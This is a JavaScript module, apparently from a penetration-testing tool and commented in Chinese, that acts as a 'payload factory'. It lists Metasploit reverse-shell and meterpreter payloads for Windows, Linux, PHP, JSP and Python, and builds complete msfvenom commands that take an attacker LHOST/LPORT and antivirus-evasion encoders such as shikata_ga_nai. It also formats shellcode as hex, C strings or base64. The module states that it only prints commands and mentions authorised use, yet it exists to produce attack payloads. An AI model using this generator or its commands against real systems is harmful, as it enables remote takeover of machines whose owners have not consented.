/**
 * 载荷工厂（Phase 4.1 / M4.1.3）
 *
 * 按目标平台/架构/类型选择载荷并生成 `msfvenom` 命令与格式化后的 shellcode。
 * 只生成文本：不执行 msfvenom、不编译、不写文件。
 */

export const PAYLOAD_TYPES = Object.freeze([
  { id: 'windows/x64/meterpreter/reverse_https', os: 'windows', arch: 'x64', kind: 'reverse', format: 'exe' },
  { id: 'windows/x64/meterpreter/reverse_tcp', os: 'windows', arch: 'x64', kind: 'reverse', format: 'exe' },
  { id: 'windows/x64/shell_reverse_tcp', os: 'windows', arch: 'x64', kind: 'reverse', format: 'exe' },
  { id: 'windows/x86/shell_reverse_tcp', os: 'windows', arch: 'x86', kind: 'reverse', format: 'exe' },
  { id: 'linux/x64/meterpreter/reverse_tcp', os: 'linux', arch: 'x64', kind: 'reverse', format: 'elf' },
  { id: 'linux/x64/shell_reverse_tcp', os: 'linux', arch: 'x64', kind: 'reverse', format: 'elf' },
  { id: 'linux/x86/shell_reverse_tcp', os: 'linux', arch: 'x86', kind: 'reverse', format: 'elf' },
  { id: 'php/meterpreter/reverse_tcp', os: 'any', arch: 'any', kind: 'web', format: 'raw' },
  { id: 'java/jsp_shell_reverse_tcp', os: 'any', arch: 'any', kind: 'web', format: 'raw' },
  { id: 'python/meterpreter/reverse_tcp', os: 'any', arch: 'any', kind: 'stager', format: 'raw' },
])

export const PAYLOAD_KINDS = Object.freeze(['reverse', 'web', 'stager'])
export const ENCODERS = Object.freeze(['x64/xor_dynamic', 'x86/shikata_ga_nai', 'cmd/powershell_base64', 'generic/none'])

/** 列出载荷。 */
export function listPayloads(filter = {}) {
  const os = filter.os ? String(filter.os) : null
  const arch = filter.arch ? String(filter.arch) : null
  const kind = filter.kind ? String(filter.kind) : null
  if (kind && !PAYLOAD_KINDS.includes(kind)) throw new Error('unknown kind: ' + kind)
  return PAYLOAD_TYPES
    .filter((payload) => (!os || payload.os === os || payload.os === 'any')
      && (!arch || payload.arch === arch || payload.arch === 'any')
      && (!kind || payload.kind === kind))
    .map((payload) => ({ ...payload }))
}

/**
 * 生成载荷计划与命令。
 *
 * @param {{os?: string, arch?: string, kind?: string, lhost?: string, lport?: number,
 *          encoder?: string, iterations?: number, format?: string, output?: string}} [input]
 */
export function planPayload(input = {}) {
  const os = input.os === undefined ? 'linux' : String(input.os)
  const arch = input.arch === undefined ? 'x64' : String(input.arch)
  const kind = input.kind === undefined ? 'reverse' : String(input.kind)
  const lhost = typeof input.lhost === 'string' && input.lhost ? input.lhost : '[LHOST]'
  const lport = input.lport === undefined ? 4444 : Number(input.lport)
  if (!Number.isInteger(lport) || lport < 1 || lport > 65535) throw new Error('invalid lport')
  if (input.encoder !== undefined && !ENCODERS.includes(String(input.encoder))) throw new Error('unknown encoder: ' + String(input.encoder))
  const iterations = input.iterations === undefined ? 0 : Number(input.iterations)
  if (!Number.isInteger(iterations) || iterations < 0 || iterations > 30) throw new Error('iterations must be 0..30')

  const candidates = listPayloads({ os, arch, kind })
  if (!candidates.length) throw new Error('no payload matches ' + os + '/' + arch + '/' + kind)
  const payload = candidates[0]
  const format = input.format === undefined ? payload.format : String(input.format)
  const output = input.output === undefined ? '[OUTPUT]' : String(input.output)

  const parts = ['msfvenom', '-p', payload.id, 'LHOST=' + lhost, 'LPORT=' + lport, '-f', format, '-o', output]
  if (input.encoder && input.encoder !== 'generic/none') {
    parts.push('-e', String(input.encoder), '-i', String(Math.max(1, iterations || 1)))
  }

  return {
    schemaVersion: 1,
    payload: payload.id,
    os: payload.os,
    arch: payload.arch,
    kind: payload.kind,
    format,
    command: parts.join(' '),
    requires: ['msfvenom', '授权范围内的 LHOST:LPORT'],
    note: '只生成命令：未执行 msfvenom、未编译、未写入文件；真实使用需在授权范围内并核对输出路径',
  }
}

/**
 * 格式化 shellcode（不生成 shellcode 本身）。
 * @param {Buffer|Uint8Array|number[]|string} bytes
 * @param {{format?: 'hex'|'c'|'base64'}} [options]
 */
export function formatShellcode(bytes, options = {}) {
  let buffer
  if (Buffer.isBuffer(bytes)) buffer = bytes
  else if (bytes instanceof Uint8Array) buffer = Buffer.from(bytes)
  else if (Array.isArray(bytes)) {
    for (const value of bytes) {
      if (!Number.isInteger(value) || value < 0 || value > 255) throw new Error('byte must be 0..255')
    }
    buffer = Buffer.from(bytes)
  } else if (typeof bytes === 'string') buffer = Buffer.from(bytes, 'hex')
  else throw new Error('bytes must be Buffer, Uint8Array, number[] or hex string')

  const format = options.format === undefined ? 'hex' : String(options.format)
  if (format === 'hex') return buffer.toString('hex')
  if (format === 'base64') return buffer.toString('base64')
  if (format === 'c') {
    const values = Array.from(buffer, (byte) => '\\x' + byte.toString(16).padStart(2, '0'))
    return '"' + values.join('') + '"'
  }
  throw new Error('unknown format: ' + format)
}
